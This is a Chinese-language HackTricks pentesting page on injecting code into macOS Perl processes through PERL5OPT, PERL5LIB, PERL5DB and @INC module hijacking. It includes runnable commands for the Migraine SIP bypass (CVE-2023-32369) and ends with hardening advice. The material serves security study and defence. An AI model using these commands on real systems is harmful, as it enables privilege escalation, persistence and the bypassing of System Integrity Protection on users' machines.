# <span class="translation-source-anchor" id="macos-perl-applications-injection"></span>macOS Perl 应用程序注入

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="via-perl5opt--perl5lib-env-variable"></span>通过 `PERL5OPT` 和 `PERL5LIB` 环境变量

使用环境变量 **`PERL5OPT`**，可以让 **Perl** 在解释器启动时执行任意命令（甚至在解析目标脚本的第一行**之前**）。  
例如，创建以下脚本：

```perl:test.pl
#!/usr/bin/perl
print "Hello from the Perl script!\n";
```

现在**导出环境变量**并执行 **perl** 脚本：

```bash
export PERL5OPT='-Mwarnings;system("whoami")'
perl test.pl # This will execute "whoami"
```

另一种方法是创建一个 Perl 模块（例如 `/tmp/pmod.pm`）：

```perl:/tmp/pmod.pm
#!/usr/bin/perl
package pmod;
system('whoami');
1; # Modules must return a true value
```

然后使用环境变量，让模块自动被找到并加载：

```bash
PERL5LIB=/tmp/ PERL5OPT=-Mpmod perl victim.pl
```

### <span class="translation-source-anchor" id="other-interesting-environment-variables"></span>其他值得关注的环境变量

- **`PERL5DB`** – 当解释器使用 **`-d`**（调试器）标志启动时，`PERL5DB` 的内容会作为 Perl 代码在调试器上下文*内部*执行。  
  如果你能同时影响特权 Perl 进程的环境**和**命令行标志，就可以执行类似这样的操作：
  
  ```bash
  export PERL5DB='system("/bin/zsh")'
  sudo perl -d /usr/bin/some_admin_script.pl   # will drop a shell before executing the script
  ```

- **`PERL5SHELL`** – 在 Windows 上，此变量控制 Perl 需要启动 shell 时使用哪个 shell 可执行文件。这里提及它仅为完整起见，因为它与 macOS 无关。

尽管 `PERL5DB` 需要使用 `-d` 开关，但常见的维护或安装脚本会在启用此标志的情况下以*root* 身份运行，以便进行详细故障排查，因此该变量可用作权限提升途径。

## <span class="translation-source-anchor" id="via-dependencies-inc-abuse"></span>通过依赖项（滥用 @INC）

可以运行以下命令，列出 Perl 将搜索的包含路径（**`@INC`**）：

```bash
perl -e 'print join("\n", @INC)'
```

macOS 13/14 上的典型输出如下：

```bash
/Library/Perl/5.30/darwin-thread-multi-2level
/Library/Perl/5.30
/Network/Library/Perl/5.30/darwin-thread-multi-2level
/Network/Library/Perl/5.30
/Library/Perl/Updates/5.30.3
/System/Library/Perl/5.30/darwin-thread-multi-2level
/System/Library/Perl/5.30
/System/Library/Perl/Extras/5.30/darwin-thread-multi-2level
/System/Library/Perl/Extras/5.30
```

返回的某些文件夹甚至不存在，但 **`/Library/Perl/5.30`** 确实存在，*不*受 SIP 保护，而且位于受 SIP 保护的文件夹*之前*。因此，如果你能以*root* 身份写入，就可以放入一个恶意模块（例如 `File/Basename.pm`），任何导入该模块的特权脚本都会*优先*加载它。

> [!WARNING]
> 你仍然需要 **root** 权限才能写入 `/Library/Perl`，而 macOS 会显示一个 **TCC** 提示，要求执行写入操作的进程获得*完全磁盘访问权限*。

例如，如果某脚本导入了 **`use File::Basename;`**，就可以创建 `/Library/Perl/5.30/File/Basename.pm`，其中包含攻击者控制的代码。

## <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-cve-2023-32369-migraine"></span>通过迁移助理绕过 SIP（CVE-2023-32369“偏头痛”）

2023 年 5 月，Microsoft 披露了 **CVE-2023-32369**，代号为 **Migraine**。这是一种后渗透技术，可让*root* 攻击者彻底**绕过系统完整性保护（SIP）**。  
存在漏洞的组件是 **`systemmigrationd`**，这是一个拥有 **`com.apple.rootless.install.heritable`** 权限的守护进程。此守护进程启动的任何子进程都会继承该权限，因此可在 SIP 限制**之外**运行。<sup>[[1]](#references)</sup>

研究人员发现的子进程中包括 Apple 签名的解释器：<sup>[[1]](#references)</sup>

```
/usr/bin/perl /usr/libexec/migrateLocalKDC …
```

由于 Perl 会遵循 `PERL5OPT`（而 Bash 会遵循 `BASH_ENV`），只要污染守护进程的*环境*，就足以在不受 SIP 限制的上下文中获得任意代码执行：<sup>[[1]](#references)[[2]](#references)</sup>

```bash
# As root
launchctl setenv PERL5OPT '-Mwarnings;system("/private/tmp/migraine.sh")'

# Trigger a migration (or just wait – systemmigrationd will eventually spawn perl)
open -a "Migration Assistant.app"   # or programmatically invoke /System/Library/PrivateFrameworks/SystemMigration.framework/Resources/MigrationUtility
```

当 `migrateLocalKDC` 运行时，`/usr/bin/perl` 会在恶意的 `PERL5OPT` 环境下启动，并在 *SIP 重新启用之前* 执行 `/private/tmp/migraine.sh`。例如，你可以通过该脚本将有效载荷复制到 **`/System/Library/LaunchDaemons`** 中，或者为文件设置 `com.apple.rootless` 扩展属性，使其**无法删除**。

Apple 已在 macOS **Ventura 13.4**、**Monterey 12.6.6** 和 **Big Sur 11.7.7** 中修复此问题，但较旧或未打补丁的系统仍容易受到攻击。<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="hardening-recommendations"></span>加固建议

1. **清除危险变量** – 特权 launchdaemon 或 cron 作业应在干净的环境中启动（例如 `launchctl unsetenv PERL5OPT`、`env -i` 等）。
2. **避免以 root 身份运行解释器**，除非确有必要。请使用编译后的二进制文件，或尽早降低权限。
3. **使用 `-T`（污点模式）运行供应商脚本**，这样启用污点检查后，Perl 会忽略 `PERL5OPT` 和其他不安全的开关。
4. **保持 macOS 为最新版本** – 当前版本已完全修复“Migraine”漏洞。

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft 安全博客 – 新的 macOS 漏洞 Migraine 可能绕过系统完整性保护（CVE-2023-32369）](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [2] [Hackyboiz – macOS：第一部分 - SIP 绕过](https://hackyboiz.github.io/2025/05/11/clalxk/MacOS_SIP-Bypass_en/)

{{#include ../../../banners/hacktricks-training.md}}
